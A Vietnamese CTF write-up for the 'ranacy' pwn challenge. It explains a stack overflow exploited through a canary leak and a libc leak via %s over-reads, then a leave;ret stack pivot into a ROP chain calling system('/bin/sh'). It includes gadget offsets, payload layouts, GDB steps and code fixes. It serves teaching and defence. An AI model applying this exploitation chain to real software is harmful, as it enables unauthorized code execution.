# KCSC Challenge 01 — ranacy: End-to-End Writeup

**Môi trường:** ELF x86-64 không PIE; glibc `2.35-0ubuntu3.11`. Phân tích và thử nghiệm trên chính `ranacy`, `libc.so.6`, `ld-linux-x86-64.so.2` được cung cấp.

## 1. Quan sát đầu tiên

```bash
file ./ranacy
readelf -W -l ./ranacy
readelf -W -d ./ranacy
nm -n ./ranacy
objdump -d -M intel ./ranacy
```

| Mitigation | Giá trị |
|---|---|
| Architecture | amd64 |
| PIE | No |
| Canary | Yes |
| NX | Yes |
| RELRO | Partial |

Các hàm quan trọng: `set_up` (`0x4011f6`), `menu` (`0x401277`), `vuln` (`0x401296`), `main` (`0x4013ba`). Không có hàm `win()` hoặc `system@plt`.

## 2. Mô hình chương trình

Pseudocode rút từ disassembly (không phải mã nguồn gốc):

```c
void vuln(void) {
    char data[0x100];
    int choice, count = 0;
    set_up(data);
    while (count <= 4) {
        menu();
        scanf("%d", &choice);
        if (choice == 1) {
            printf("Please enter some data:\n> ");
            read(0, data, 0x120);
        } else if (choice == 2) {
            printf("Starting data observation...\nData: %s\n", data);
        } else if (choice == 3) {
            puts("Processing your request...");
            break;
        } else {
            puts("Invalid choice, please try again.");
        }
        count++;
    }
}
```

Lưu ý `set_up()` ngoài việc bỏ buffering còn thực hiện:

```c
memset(data, 0, 0x100);
memset(data + 0x120, 0x20, 8);
```

Lệnh thứ hai đặt tám byte ASCII space (`0x20`) tại saved RBP của `main`. Nhờ đó chuỗi in bởi `%s` dễ đi qua vùng này để gặp return address trong libc.

## 3. Stack layout

`data = rbp - 0x110`, nên:

| Offset từ data | Nội dung |
|---|---|
| `0x000–0x0ff` | `data[0x100]` |
| `0x100–0x107` | Padding |
| `0x108–0x10f` | Canary |
| `0x110–0x117` | Saved RBP của `vuln` (địa chỉ RBP của `main`) |
| `0x118–0x11f` | Saved RIP của `vuln` (`0x4013cc`) |
| `0x120–0x127` | Saved RBP của `main`, được `set_up` gán tám dấu cách |
| `0x128–0x12f` | Saved RIP của `main`, trong libc |

`read(0, data, 0x120)` có thể ghi đến hết Saved RIP của `vuln`; nó không thể ghi tới một chuỗi ROP tùy ý nằm *sau* Saved RIP. Do đó cần một **stack pivot** vào vùng dữ liệu ta đã kiểm soát.

## 4. Leak Canary bằng lượt 1 và 2

Ghi `0x108` byte `A` rồi thêm một byte `B`:

```python
input_data(b'A' * 0x108 + b'B')
```

`B` thay byte thấp của canary, thường là NUL (`0x00`). Vì `%s` chỉ dừng ở NUL, trong lượt 2 nó in tiếp 7 byte cao của Canary và các byte thấp của Saved RBP.

```python
data = observe()     # chỉ nội dung sau "Data: "
canary = u64(b'\x00' + data[0x109:0x110])
main_rbp = u64(data[0x110:0x116].ljust(8, b'\x00'))
```

`u64()` coi các byte theo little-endian. Khôi phục byte thấp Canary thành `0x00`, vì trước đó ta đã thay nó bằng `B`.

Do `vuln` được gọi từ `main` theo prologue thông thường, có quan hệ:

```text
vuln_rbp = main_rbp - 0x10
buffer   = vuln_rbp - 0x110
         = main_rbp - 0x120
```

Phải có địa chỉ buffer để pivot stack về đúng nơi chứa ROP chain. Đôi khi các byte leak chứa NUL sớm, khi đó script đơn giản cần chạy lại trong một process mới.

## 5. Leak libc bằng lượt 3 và 4

Ghi đầy `0x120` byte khác zero. Đây là lúc canary bị sửa hoàn toàn, nhưng vòng lặp chưa kết thúc nên chương trình chưa gọi kiểm tra `__stack_chk_fail`.

```python
input_data(b'C' * 0x120)
leak = observe()
```

Bố cục khi in:

```text
0x000 .. 0x11f:  'C' * 0x120
0x120 .. 0x127:  0x20 * 8       (do set_up)
0x128 ..       :  saved return address của main ở libc
```

Từ disassembly của libc được cung cấp, `main` được gọi tại `__libc_start_call_main+0x7e` và sẽ trả về địa chỉ `__libc_start_call_main+0x80` (`0x29d90`).

```asm
29d8e: call rax
29d90: mov edi, eax
```

Vậy:

```python
libc_return = u64(leak[0x128:0x12e].ljust(8, b'\0'))
libc_base = libc_return - 0x29d90
```

`libc_base` phải căn theo trang (thường `libc_base & 0xfff == 0`). Đây là kiểm tra hợp lý để phát hiện leak không đầy đủ.

## 6. Tại sao không đặt ROP chain ngay sau return address?

Bởi vì `read()` chỉ ghi được tới cuối offset `0x11f`. Stack sau Saved RIP (`0x120` trở đi) nằm ngoài số byte chúng ta có thể nhập trong lần đọc này. Vì vậy không thể đơn giản nối `pop rdi; ret`, `/bin/sh`, `system` phía sau Saved RIP.

Ta đặt ROP chain ngay trong `data[0x100]` và dùng **`leave; ret`** để pivot.

Các gadget:

| Gadget / giá trị | Địa chỉ hoặc offset |
|---|---|
| `leave; ret` | `0x401275` (binary) |
| `ret` | `0x401276` (binary) |
| `pop rdi; ret` | `libc_base + 0x2a3e5` |
| `/bin/sh\x00` | `libc_base + 0x1d8678` |
| `system` | `libc_base + 0x50d70` |
| `exit` | `libc_base + 0x455f0` |

Chuỗi đặt tại buffer:

```text
buf + 0x00 : 0                        fake saved rbp
buf + 0x08 : 0x401276                 ret để căn chỉnh stack
buf + 0x10 : libc_base + 0x2a3e5      pop rdi; ret
buf + 0x18 : libc_base + 0x1d8678     /bin/sh
buf + 0x20 : libc_base + 0x50d70      system
buf + 0x28 : libc_base + 0x455f0      exit
...
buf + 0x108: recovered canary
buf + 0x110: buf                      saved rbp của vuln bị thay
buf + 0x118: 0x401275                 saved rip -> leave; ret
```

Khi `vuln` kết thúc, kiểm tra Canary thành công. Epilogue `leave; ret` khôi phục RBP bằng `buf` và chuyển RIP đến gadget `leave; ret` tại `0x401275`. Gadget này thực hiện `rsp = rbp = buf`, `pop rbp` từ fake stack, rồi `ret` vào chuỗi gadget đặt trong buffer.

Lệnh `ret` bổ sung ở đầu fake stack để căn chỉnh RSP trước khi vào `system`, tránh lỗi alignment ở một số đường thực thi.

## 7. Chuỗi năm lượt menu

| Lượt | Lệnh | Kết quả |
|---|---|---|
| 1 | `Input data`: `A*0x108 + B` | Ghi đè một byte thấp Canary |
| 2 | `Observe data` | Lấy Canary và Saved RBP, tính `buf` |
| 3 | `Input data`: `C*0x120` | Chuẩn bị OOB read qua RIP của main |
| 4 | `Observe data` | Lấy return address thuộc libc, tính base |
| 5 | `Input data`: fake ROP stack + Canary đúng + pivot | Để vòng lặp kết thúc và chạy chuỗi ROP |

Không cần dùng menu option 3: khi lượt thứ năm hoàn thành, biến đếm vượt 4 nên vòng lặp tự kết thúc.

## 8. Script và chạy thử

Tập tin `solve.py` đi kèm sử dụng hoàn toàn Python standard library để có thể chạy ngay trong môi trường không cài pwntools. `solve_pwntools.py` là bản viết lại ngắn gọn bằng pwntools; đã kiểm tra cú pháp nhưng chưa kiểm tra thực thi trong môi trường này.

```bash
cd ranacy_lab
python3 solve.py
# hoặc nếu đã có pwntools:
python3 solve_pwntools.py
```

Một lần chạy trên bộ file đã cung cấp:

```text
[+] Canary     : 0x342b676998d1d000
[+] Buffer     : 0x7fff93c407b0
[+] Libc base  : 0x7fcf863f5000
RANACY_PWNED
uid=0(root) gid=0(root) groups=0(root)
```

Đây là kết quả trong container thử nghiệm. Byte NUL ngẫu nhiên bên trong Canary hoặc địa chỉ có thể làm leak bị cắt sớm, nên script có kiểm tra lỗi và một số lần cần chạy lại.

## 9. Debug với GDB/Pwndbg

Tại binary (địa chỉ non-PIE):

```gdb
set disassembly-flavor intel
b *0x401332     # read tại nhánh input
b *0x40135d     # printf Data: %s
b *0x4013a4     # kiểm tra Canary trước khi leave
b *0x4013b8     # leave; ret của vuln
run
```

Ở breakpoint sau prologue `vuln`, xem:

```gdb
set $buf = $rbp - 0x110
x/40gx $buf
x/gx $rbp - 0x8
x/gx $rbp
x/gx $rbp + 0x8
x/gx $rbp + 0x18
```

Đặt breakpoint ở `printf` để quan sát byte NUL đầu tiên và các byte còn lại. Ở breakpoint cuối, so sánh Canary được lưu với `fs:0x28`:

```gdb
x/gx $rbp - 0x8
p/x *(unsigned long long*)($rbp-0x8)
```

## 10. Kiến thức rút ra

1. `read` không thêm NUL, không tự giới hạn theo kích thước mảng.
2. `printf("%s")` không biết kích thước mảng; chuỗi thiếu NUL gây out-of-bounds read.
3. Stack Canary có byte thấp bằng 0 để làm khó leak bằng các chuỗi C, nhưng đọc/ghi theo byte có thể làm lộ phần còn lại khi logic bị sai.
4. `set_up` đã chủ động ghi 8 dấu cách vào saved RBP của `main`, tạo điều kiện cho libc return address nằm trên đường đọc `%s`.
5. Non-PIE không loại bỏ nhu cầu leak libc khi ASLR còn bật.
6. Saved RBP hữu ích để tính vị trí buffer trên stack, từ đó xây dựng stack pivot.
7. `leave; ret` cho phép tận dụng ROP chain đặt ở một vùng dữ liệu đã kiểm soát khi `read` không thể ghi dài ra sau saved RIP.
8. Cần kiểm tra stack alignment khi gọi hàm libc qua ROP.
9. Luôn phân biệt địa chỉ thuộc libc, địa chỉ stack và các offset cố định trong binary.

## 11. Cách sửa code

- Không đọc hơn kích thước thật của buffer; dùng `read(0, data, sizeof(data) - 1)` và xử lý `ssize_t` trả về.
- Đảm bảo có `\0` trong giới hạn buffer trước khi dùng `%s`.
- Không sử dụng `memset` với địa chỉ nằm ngoài đối tượng, đặc biệt không ghi vào saved frame của caller.
- Kiểm tra giá trị trả về của `scanf` và `read`, và xử lý EOF đúng cách.
- Tiếp tục bật Canary, NX, ASLR, PIE và RELRO đầy đủ; các cơ chế này là lớp bảo vệ bổ sung, không thay thế việc sửa lỗ hổng.

**Kết luận:** ranacy là bài phối hợp Stack Overflow, Canary Leak, libc Leak và Stack Pivot. Điểm mấu chốt là năm lượt menu dùng chung stack frame và khả năng đọc vượt buffer qua `%s`, cho phép khôi phục những giá trị cần thiết trước khi hàm kiểm tra Canary.

